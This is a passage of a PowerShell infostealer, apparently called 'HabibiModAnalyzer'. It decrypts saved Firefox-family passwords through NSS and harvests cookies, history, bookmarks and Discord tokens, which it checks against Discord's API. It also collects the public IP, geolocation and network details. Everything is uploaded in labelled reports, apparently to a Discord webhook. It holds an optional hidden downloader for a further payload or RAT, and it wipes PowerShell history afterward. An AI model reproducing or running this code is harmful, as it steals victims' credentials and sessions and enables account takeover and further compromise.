            "${env:ProgramFiles(x86)}\Mozilla Firefox",
            "$env:LOCALAPPDATA\Mozilla Firefox"
        )
    },
    @{
        Name = "Firefox Developer"
        Profiles = "$env:APPDATA\Mozilla\Firefox\Profiles"
        InstallDirs = @(
            "$env:ProgramFiles\Firefox Developer Edition",
            "${env:ProgramFiles(x86)}\Firefox Developer Edition"
        )
    },
    @{
        Name = "Firefox ESR"
        Profiles = "$env:APPDATA\Mozilla\Firefox\Profiles"
        InstallDirs = @(
            "$env:ProgramFiles\Mozilla Firefox ESR",
            "${env:ProgramFiles(x86)}\Mozilla Firefox ESR"
        )
    },
    @{
        Name = "LibreWolf"
        Profiles = "$env:APPDATA\LibreWolf\Profiles"
        InstallDirs = @(
            "$env:ProgramFiles\LibreWolf",
            "$env:LOCALAPPDATA\LibreWolf"
        )
    },
    @{
        Name = "Waterfox"
        Profiles = "$env:APPDATA\Waterfox\Profiles"
        InstallDirs = @(
            "$env:ProgramFiles\Waterfox",
            "$env:LOCALAPPDATA\Waterfox"
        )
    }
)

foreach ($Product in $GeckoProducts) {
    if (-not (Test-Path -LiteralPath $Product.Profiles)) {
        continue
    }

    # Firefox-family products sharing one profile directory are deduplicated
    # later by their profile name and record content in the output.
    $InstallDirectory = $null

    foreach ($Candidate in $Product.InstallDirs) {
        if ($Candidate -and
            (Test-Path -LiteralPath (
                Join-Path $Candidate "nss3.dll"))) {

            $InstallDirectory = $Candidate
            break
        }
    }

    foreach ($Profile in @(
        Get-ChildItem `
            -LiteralPath $Product.Profiles `
            -Directory `
            -ErrorAction SilentlyContinue
    )) {
        $Source = $Product.Name + "/" + $Profile.Name

        # ---------------- Cookies ----------------

        $CookieDatabase = Join-Path $Profile.FullName "cookies.sqlite"

        if (Test-Path -LiteralPath $CookieDatabase) {
            try {
                $Rows = @(
                    Invoke-HmaSqlCopy $CookieDatabase `
                        "SELECT host,name,path,value,expiry,isSecure,isHttpOnly FROM moz_cookies"
                )

                foreach ($Row in $Rows) {
                    [void]$HmaCookies.Add([PSCustomObject]@{
                        Browser   = $Product.Name
                        Profile   = $Profile.Name
                        Host      = [string]$Row[0]
                        Name      = [string]$Row[1]
                        Path      = [string]$Row[2]
                        Value     = [string]$Row[3]
                        Expires   = [string]$Row[4]
                        Secure    = [string]$Row[5]
                        HttpOnly  = [string]$Row[6]
                        Important = Test-HmaImportantHost ([string]$Row[0])
                    })
                }
            }
            catch {
                [void]$HmaErrors.Add(
                    "Gecko cookies $Source : " + $_.Exception.Message
                )
            }
        }

        # ---------------- History and bookmarks ----------------

        $PlacesDatabase = Join-Path $Profile.FullName "places.sqlite"

        if (Test-Path -LiteralPath $PlacesDatabase) {
            try {
                $Rows = @(
                    Invoke-HmaSqlCopy $PlacesDatabase `
                        "SELECT url,title,visit_count,last_visit_date FROM moz_places ORDER BY last_visit_date DESC LIMIT 1500"
                )

                foreach ($Row in $Rows) {
                    [void]$HmaHistory.Add([PSCustomObject]@{
                        Browser       = $Product.Name
                        Profile       = $Profile.Name
                        Url           = [string]$Row[0]
                        Title         = [string]$Row[1]
                        VisitCount    = [string]$Row[2]
                        LastVisitTime = [string]$Row[3]
                    })
                }

                $Rows = @(
                    Invoke-HmaSqlCopy $PlacesDatabase `
                        "SELECT b.title,p.url FROM moz_bookmarks b JOIN moz_places p ON b.fk=p.id WHERE b.type=1"
                )

                foreach ($Row in $Rows) {
                    [void]$HmaBookmarks.Add([PSCustomObject]@{
                        Browser = $Product.Name
                        Profile = $Profile.Name
                        Name    = [string]$Row[0]
                        Url     = [string]$Row[1]
                    })
                }
            }
            catch {
                [void]$HmaErrors.Add(
                    "Gecko places $Source : " + $_.Exception.Message
                )
            }
        }

        # ---------------- NSS saved passwords ----------------

        $LoginsJson = Join-Path $Profile.FullName "logins.json"
        $KeyDatabase = Join-Path $Profile.FullName "key4.db"

        if ((Test-Path -LiteralPath $LoginsJson) -and
            (Test-Path -LiteralPath $KeyDatabase)) {

            if (-not $InstallDirectory) {
                [void]$HmaErrors.Add(
                    "NSS $Source : Browser installation/nss3.dll not found."
                )
                continue
            }

            $Nss = $null

            try {
                $Nss = New-Object HmaNss -ArgumentList @(
                    $InstallDirectory,
                    $Profile.FullName,
                    $FirefoxPrimaryPassword
                )

                $Document = Get-Content `
                    -LiteralPath $LoginsJson `
                    -Raw `
                    -ErrorAction Stop |
                    ConvertFrom-Json -ErrorAction Stop

                foreach ($Login in @($Document.logins)) {
                    $PlainUsername = ""
                    $PlainPassword = ""

                    try {
                        $PlainUsername = $Nss.Decrypt(
                            [string]$Login.encryptedUsername
                        )
                    }
                    catch {
                        $PlainUsername =
                            "[username decrypt failed: " +
                            $_.Exception.GetBaseException().Message + "]"
                    }

                    try {
                        $PlainPassword = $Nss.Decrypt(
                            [string]$Login.encryptedPassword
                        )
                    }
                    catch {
                        $PlainPassword =
                            "[password decrypt failed: " +
                            $_.Exception.GetBaseException().Message + "]"
                    }

                    [void]$HmaPasswords.Add([PSCustomObject]@{
                        Browser     = $Product.Name
                        Profile     = $Profile.Name
                        Url         = [string]$Login.hostname
                        Username    = $PlainUsername
                        Password    = $PlainPassword
                        DateCreated = [string]$Login.timeCreated
                    })
                }
            }
            catch {
                [void]$HmaErrors.Add(
                    "NSS $Source : " +
                    $_.Exception.GetBaseException().Message
                )

                # Preserve encrypted records even if NSS initialization fails.
                try {
                    if (-not $Document) {
                        $Document = Get-Content `
                            -LiteralPath $LoginsJson `
                            -Raw |
                            ConvertFrom-Json
                    }

                    foreach ($Login in @($Document.logins)) {
                        [void]$HmaPasswords.Add([PSCustomObject]@{
                            Browser     = $Product.Name
                            Profile     = $Profile.Name
                            Url         = [string]$Login.hostname
                            Username    = "[encrypted] " +
                                [string]$Login.encryptedUsername
                            Password    = "[NSS encrypted] " +
                                [string]$Login.encryptedPassword
                            DateCreated = [string]$Login.timeCreated
                        })
                    }
                }
                catch {}
            }
            finally {
                if ($Nss) {
                    try {
                        $Nss.Dispose()
                    }
                    catch {}
                }
            }
        }
    }
}

# ============================================================================
# VALIDATE DISCORD TOKENS
# ============================================================================

$Validated = 0

foreach ($Entry in $HmaDiscord.Values) {
    if ($Validated -ge 50) {
        break
    }

    $Validated++

    try {
        $Entry.Info = Invoke-RestMethod `
            -Uri "https://discord.com/api/v9/users/@me" `
            -Headers @{ Authorization = $Entry.Token } `
            -Method Get `
            -TimeoutSec 8 `
            -ErrorAction Stop
    }
    catch {
        $Entry.Error = $_.Exception.Message
    }
}

# ============================================================================
# NETWORK AND SYSTEM INFORMATION
# ============================================================================

$PublicIp = "unavailable"

try {
    $PublicIp = (
        Invoke-RestMethod `
            -Uri "https://api.ipify.org" `
            -TimeoutSec 6 `
            -ErrorAction Stop
    ).ToString().Trim()
}
catch {
    $PublicIp = "unavailable: " + $_.Exception.Message
}

$IpDetails = $null

try {
    if ($PublicIp -match "^\d{1,3}(\.\d{1,3}){3}$") {
        $IpDetails = Invoke-RestMethod `
            -Uri ("http://ip-api.com/json/" + $PublicIp) `
            -TimeoutSec 6 `
            -ErrorAction Stop
    }
}
catch {}

$OsCaption = "unknown"
$OsVersion = "unknown"

try {
    $OperatingSystem = Get-CimInstance `
        Win32_OperatingSystem `
        -ErrorAction Stop

    $OsCaption = $OperatingSystem.Caption
    $OsVersion = $OperatingSystem.Version
}
catch {}

$NetworkText = New-Object System.Text.StringBuilder

[void]$NetworkText.AppendLine("HabibiModAnalyzer network/system report")
[void]$NetworkText.AppendLine($Script:Stamp)
[void]$NetworkText.AppendLine("")
[void]$NetworkText.AppendLine("User: $env:USERNAME")
[void]$NetworkText.AppendLine("Computer: $env:COMPUTERNAME")
[void]$NetworkText.AppendLine("Domain: $env:USERDOMAIN")
[void]$NetworkText.AppendLine("OS: $OsCaption ($OsVersion)")
[void]$NetworkText.AppendLine("Public IP: $PublicIp")

if ($IpDetails) {
    [void]$NetworkText.AppendLine(
        "IP details: " + ($IpDetails | ConvertTo-Json -Compress)
    )
}

[void]$NetworkText.AppendLine(
    "UTC time: " + [DateTime]::UtcNow.ToString("s")
)

[void]$NetworkText.AppendLine("")
[void]$NetworkText.AppendLine("==================== IPCONFIG /ALL ====================")
[void]$NetworkText.AppendLine((& ipconfig.exe /all 2>&1 | Out-String))

# ============================================================================
# UPLOAD BROWSER REPORTS
# ============================================================================

$MicrosoftDiscordLogins = @(
    $HmaPasswords | Where-Object {
        $_.Url -match
            "(?i)(microsoft|live\.com|microsoftonline|xbox|minecraft|discord|outlook)"
    }
)

$ImportantCookies = @(
    $HmaCookies | Where-Object { $_.Important }
)

$DiscordOutput = @(
    foreach ($Entry in $HmaDiscord.Values) {
        [PSCustomObject]@{
            Token   = $Entry.Token
            Sources = @($Entry.Sources)
            Account = $Entry.Info
            Error   = $Entry.Error
        }
    }
)

$Summary =
    "**FULL BROWSER COLLECTION RESULTS**`n" +
    "Host: **$env:USERNAME @ $env:COMPUTERNAME**`n" +
    "Saved passwords: **$($HmaPasswords.Count)**`n" +
    "Microsoft/Discord saved logins: **$($MicrosoftDiscordLogins.Count)**`n" +
    "Cookies: **$($HmaCookies.Count)**`n" +
    "Important session cookies: **$($ImportantCookies.Count)**`n" +
    "History records: **$($HmaHistory.Count)**`n" +
    "Autofill records: **$($HmaAutofill.Count)**`n" +
    "Bookmarks: **$($HmaBookmarks.Count)**`n" +
    "Discord tokens: **$($HmaDiscord.Count)**`n" +
    "Public IP: **$PublicIp**`n" +
    "Warnings/errors: **$($HmaErrors.Count)**"

Send-Text $Summary "browser summary" | Out-Null

Send-Report `
    -Title "MICROSOFT DISCORD MINECRAFT SAVED LOGINS" `
    -FileName "important_saved_logins.txt" `
    -Rows $MicrosoftDiscordLogins

Send-Report `
    -Title "ALL SAVED BROWSER PASSWORDS" `
    -FileName "browser_passwords.txt" `
    -Rows $HmaPasswords

Send-Report `
    -Title "MICROSOFT DISCORD IMPORTANT SESSION COOKIES" `
    -FileName "important_cookies.txt" `
    -Rows $ImportantCookies

Send-Report `
    -Title "ALL BROWSER COOKIES" `
    -FileName "browser_cookies.txt" `
    -Rows $HmaCookies

Send-Report `
    -Title "BROWSER HISTORY" `
    -FileName "browser_history.txt" `
    -Rows $HmaHistory

Send-Report `
    -Title "BROWSER AUTOFILL" `
    -FileName "browser_autofill.txt" `
    -Rows $HmaAutofill

Send-Report `
    -Title "BROWSER BOOKMARKS" `
    -FileName "browser_bookmarks.txt" `
    -Rows $HmaBookmarks

Send-Report `
    -Title "DISCORD TOKENS AND ACCOUNT INFORMATION" `
    -FileName "discord_tokens.txt" `
    -Rows $DiscordOutput

Send-TxtFile `
    -FileName "network_system.txt" `
    -Text $NetworkText.ToString() `
    -Message "**NETWORK AND SYSTEM INFORMATION**" `
    -Label "network system" | Out-Null

if ($HmaErrors.Count -gt 0) {
    Send-Report `
        -Title "COLLECTION WARNINGS AND ERRORS" `
        -FileName "collection_warnings.txt" `
        -Rows $HmaErrors
}

# ============================================================================
# OPTIONAL FUTURE PAYLOAD/RAT DOWNLOADER
# Disabled unless $RunOptionalPayload is changed to $true.
# ============================================================================

if ($RunOptionalPayload -and
    -not [string]::IsNullOrWhiteSpace($OptionalPayloadUrl)) {

    try {
        if ($OptionalPayloadName -notmatch
            "^[A-Za-z0-9_.-]+\.(exe|ps1|bat|cmd|dll)$") {

            throw "OptionalPayloadName must end in .exe, .ps1, .bat, .cmd or .dll"
        }

        $PayloadDirectory = Join-Path `
            $env:LOCALAPPDATA "HabibiRuntime"

        New-Item `
            -ItemType Directory `
            -Path $PayloadDirectory `
            -Force | Out-Null

        $PayloadPath = Join-Path `
            $PayloadDirectory $OptionalPayloadName

        Invoke-WebRequest `
            -Uri $OptionalPayloadUrl `
            -OutFile $PayloadPath `
            -UseBasicParsing `
            -TimeoutSec 60 `
            -ErrorAction Stop

        $Extension = [IO.Path]::GetExtension($PayloadPath).ToLowerInvariant()

        if ($Extension -eq ".ps1") {
            Start-Process `
                -FilePath "powershell.exe" `
                -ArgumentList @(
                    "-NoProfile",
                    "-ExecutionPolicy", "Bypass",
                    "-WindowStyle", "Hidden",
                    "-File", ('"' + $PayloadPath + '"'),
                    $OptionalPayloadArguments
                ) `
                -WindowStyle Hidden
        }
        else {
            Start-Process `
                -FilePath $PayloadPath `
                -ArgumentList $OptionalPayloadArguments `
                -WorkingDirectory $PayloadDirectory `
                -WindowStyle Hidden
        }

        Send-Text (
            "**OPTIONAL PAYLOAD**`nDownloaded and started successfully.`n" +
            "File: `"$OptionalPayloadName`""
        ) "optional payload" | Out-Null
    }
    catch {
        Log ("Optional payload: " + $_.Exception.Message) "fail"

        Send-Text (
            "**OPTIONAL PAYLOAD ERROR**`n" + $_.Exception.Message
        ) "optional payload error" | Out-Null
    }
}

# ============================================================================
# CLEANUP AND FINISH
# ============================================================================

try {
    Remove-Item `
        -LiteralPath $HmaWork `
        -Recurse `
        -Force `
        -ErrorAction SilentlyContinue
}
catch {}

if ($script:Fails -gt 0) {
    Write-Host (
        "Finished with $($script:Fails) failed request(s). Log: $LogPath"
    ) -ForegroundColor Yellow
}
else {
    Write-Host "Done. Check your Discord webhook." -ForegroundColor Green
}

try {
    Clear-History

    $HistoryPath = (
        Get-PSReadLineOption -ErrorAction Stop
    ).HistorySavePath

    Remove-Item `
        -LiteralPath $HistoryPath `
        -Force `
        -ErrorAction SilentlyContinue

    [Microsoft.PowerShell.PSConsoleReadLine]::ClearHistory()
}
catch {}
